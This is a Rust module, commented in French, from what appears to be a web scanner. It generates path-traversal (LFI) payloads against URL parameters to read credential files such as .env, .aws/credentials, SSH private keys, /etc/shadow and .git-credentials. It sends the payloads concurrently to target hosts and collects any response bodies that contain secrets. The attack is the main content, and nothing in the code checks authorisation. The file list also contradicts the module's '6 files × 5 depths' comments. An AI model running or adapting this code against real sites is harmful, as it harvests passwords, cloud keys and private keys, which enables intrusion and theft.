//! LFI (Local File Inclusion) / Path Traversal ciblé credentials uniquement
//!
//! Teste 30 payloads par paramètre suspect (6 fichiers × 5 profondeurs) :
//! - .env / .env.production (AWS keys, SMTP, API tokens)
//! - wp-config.php (WordPress SMTP)
//! - .aws/credentials (AWS keys)
//! - config/secrets.yml (Rails secret_key_base)
//! - etc/passwd (Unix users)

use dashmap::DashMap;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, OnceLock};
use url::Url;

/// Budget de payloads LFI par host (séparé de SSRF)
static LFI_BUDGETS: OnceLock<Arc<DashMap<String, AtomicUsize>>> = OnceLock::new();

fn get_lfi_budgets() -> &'static Arc<DashMap<String, AtomicUsize>> {
    LFI_BUDGETS.get_or_init(|| Arc::new(DashMap::new()))
}

pub(crate) fn consume_lfi_budget(host: &str, amount: usize) {
    let budgets = get_lfi_budgets();
    let entry = budgets.entry(host.to_string()).or_insert_with(|| {
        AtomicUsize::new(crate::config::LFI_BUDGET_PER_HOST)
    });
    
    // Compare-exchange loop comme WAF consume_variant_budget pour éviter race condition
    loop {
        let current = entry.load(Ordering::Relaxed);
        if current == 0 {
            break;
        }
        let to_sub = amount.min(current);
        let new_val = current - to_sub;
        match entry.compare_exchange_weak(current, new_val, Ordering::Relaxed, Ordering::Relaxed) {
            Ok(_) => break,
            Err(_) => continue, // Retry sur contention
        }
    }
}

pub(crate) fn get_remaining_lfi_budget(host: &str) -> usize {
    let budgets = get_lfi_budgets();
    budgets.get(host)
        .map(|e| e.load(Ordering::Relaxed))
        .unwrap_or(crate::config::LFI_BUDGET_PER_HOST)
}


/// Fichiers contenant des credentials (high-value targets)
const CREDENTIAL_FILES: &[&str] = &[
    // Configuration apps
    ".env",
    ".env.local",
    ".env.production",
    "wp-config.php",
    "configuration.php",
    "config.php",
    "database.yml",
    "config/database.yml",
    "config/secrets.yml",
    
    // AWS
    ".aws/credentials",
    ".aws/config",
    
    // SSH
    ".ssh/id_rsa",
    ".ssh/id_ed25519",
    ".ssh/known_hosts",
    ".ssh/config",
    
    // MySQL
    ".my.cnf",
    "etc/mysql/debian.cnf",
    
    // PostgreSQL
    ".pgpass",
    
    // Git
    ".git/config",
    ".git-credentials",
    
    // Docker
    ".docker/config.json",
    
    // Kubernetes
    ".kube/config",
    
    // System
    "etc/passwd",
    "etc/shadow",
    "proc/self/environ",
];

/// Profondeurs de traversal (5 niveaux pour couvrir les sous-répertoires profonds)
const TRAVERSAL_DEPTHS: &[&str] = &[
    "../",
    "../../",
    "../../../",
    "../../../../",
    "../../../../../",
];

/// Paramètres suspects dans les URLs qui peuvent être vulnérables au LFI
const SUSPECT_PARAMS: &[&str] = &[
    "file", "page", "path", "doc", "document", "folder", "template",
    "include", "load", "read", "download", "view", "show", "open",
];

/// Indicateurs de succès LFI dans la réponse
const SUCCESS_INDICATORS: &[&str] = &[
    // .env indicators (très spécifiques)
    "DB_PASSWORD=",
    "AWS_ACCESS_KEY_ID=",
    "AWS_SECRET_ACCESS_KEY=",
    "SMTP_PASSWORD=",
    "MAIL_PASSWORD=",
    "API_KEY=",
    "SECRET_KEY=",
    
    // wp-config.php indicators
    "DB_NAME",
    "DB_USER",
    "define('DB_",
    
    // AWS credentials indicators (plus spécifiques - éviter collision avec TOML/JSON)
    "aws_access_key_id",           // Sans [default] seul
    "aws_secret_access_key",
    "aws_session_token",
    
    // Rails secrets.yml indicators (plus spécifiques)
    "secret_key_base:",
    "production:\n  secret_key_base:",
    
    // /etc/passwd indicators
    "root:x:0:0:",
    "/bin/bash",
    "/sbin/nologin",
];

/// Génère tous les payloads LFI pour une URL donnée (limité par params)
pub fn generate_lfi_payloads(url: &str, max_params: usize) -> Vec<String> {
    let mut payloads = Vec::new();
    
    // Parse l'URL pour extraire les paramètres
    let Ok(parsed_url) = Url::parse(url) else {
        return payloads;
    };
    
    let mut params_tested = 0;
    
    // Pour chaque paire query param
    for (param_name, _param_value) in parsed_url.query_pairs() {
        // Budget atteint
        if params_tested >= max_params {
            break;
        }
        
        // Vérifie si le paramètre est suspect
        if !SUSPECT_PARAMS.iter().any(|p| param_name.to_lowercase().contains(p)) {
            continue;
        }
        
        params_tested += 1;
        
        // Génère les payloads : chaque fichier × chaque profondeur
        for file in CREDENTIAL_FILES {
            for depth in TRAVERSAL_DEPTHS {
                let payload = format!("{}{}", depth, file);
                
                // Remplace la valeur du paramètre par le payload
                let mut new_url = parsed_url.clone();
                new_url.query_pairs_mut().clear().extend_pairs(
                    parsed_url.query_pairs().map(|(k, v)| {
                        if k == param_name {
                            (k, payload.as_str().into())
                        } else {
                            (k, v)
                        }
                    })
                );
                
                payloads.push(new_url.to_string());
            }
        }
    }
    
    payloads
}

/// Vérifie si une réponse indique un succès LFI (fichier credential lu)
pub fn is_lfi_success(response_body: &str) -> bool {
    // Si le body est trop petit, probablement pas un fichier credential
    if response_body.len() < 20 {
        return false;
    }
    
    // Vérifie la présence d'indicateurs de credentials
    SUCCESS_INDICATORS.iter().any(|indicator| {
        response_body.contains(indicator)
    })
}

/// Teste tous les payloads LFI sur une URL suspecte (avec budget host séparé)
pub async fn test_lfi(
    pool: &crate::fetch::FingerprintPool,
    concurrency: &crate::concurrency::ConcurrencyControl,
    url: &str,
    host: &str,
) -> Result<Vec<(String, String)>, crate::errors::FetchError> {
    use tokio::task::JoinSet;
    
    // Check budget LFI restant pour ce host
    let budget_remaining = get_remaining_lfi_budget(host);
    if budget_remaining == 0 {
        return Ok(Vec::new());
    }
    
    // Génère les payloads (limité par config)
    let payloads = generate_lfi_payloads(url, crate::config::LFI_SSRF_MAX_PARAMS_PER_URL);
    
    if payloads.is_empty() {
        return Ok(Vec::new());
    }
    
    // Réserver le budget d'un coup pour éviter race conditions
    let to_test = payloads.len().min(budget_remaining);
    consume_lfi_budget(host, to_test);
    
    // Parallélisation interne avec JoinSet (fan-out 8)
    let mut set = JoinSet::new();
    let mut findings = Vec::new();
    
    for payload_url in payloads.into_iter().take(to_test) {
        // Limiter la concurrence interne (fan-out 8) AVANT de spawn
        while set.len() >= 8 {
            if let Some(Ok(Some(finding))) = set.join_next().await {
                findings.push(finding);
            }
        }
        
        let pool = pool.clone();
        let concurrency = concurrency.clone();
        let host = host.to_string();
        
        set.spawn(async move {
            match crate::pipeline::fetch_limited(&pool, &concurrency, &host, &payload_url).await {
                Ok(response) if response.is_success() => {
                    let body = response.text().unwrap_or_default();
                    if is_lfi_success(&body) {
                        Some((payload_url, body))
                    } else {
                        None
                    }
                }
                _ => None,
            }
        });
    }
    
    // Collecter tous les résultats restants
    while let Some(result) = set.join_next().await {
        if let Ok(Some(finding)) = result {
            findings.push(finding);
        }
    }
    
    Ok(findings)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_generate_lfi_payloads() {
        let url = "https://example.com/view.php?file=report.pdf&id=123";
        let payloads = generate_lfi_payloads(url, 2); // Test avec max 2 params
        
        // Avec 2 params max et 1 seul suspect (file), génère 6 fichiers × 5 profondeurs = 30 payloads
        assert!(payloads.len() <= 60); // Max théorique si 2 params suspects
        assert!(!payloads.is_empty());
        
        // Vérifie qu'on a bien des payloads traversal (encodés en %2F par extend_pairs)
        assert!(payloads.iter().any(|p| p.contains("..%2F.env")));
        assert!(payloads.iter().any(|p| p.contains("..%2F..%2F..%2F..%2F.env")));
        assert!(payloads.iter().any(|p| p.contains("..%2Fwp-config.php")));
    }

    #[test]
    fn test_is_lfi_success() {
        // Contenu .env typique
        let env_content = "DB_PASSWORD=secret123\nAWS_ACCESS_KEY_ID=AKIA...\n";
        assert!(is_lfi_success(env_content));
        
        // Contenu wp-config.php typique
        let wp_content = "define('DB_NAME', 'wordpress');\ndefine('DB_PASSWORD', 'pass');";
        assert!(is_lfi_success(wp_content));
        
        // Contenu AWS credentials
        let aws_content = "[default]\naws_access_key_id = AKIA...\naws_secret_access_key = ...";
        assert!(is_lfi_success(aws_content));
        
        // Contenu non-credential
        assert!(!is_lfi_success("<!DOCTYPE html><html>..."));
        assert!(!is_lfi_success("Not found"));
        assert!(!is_lfi_success(""));
    }
}
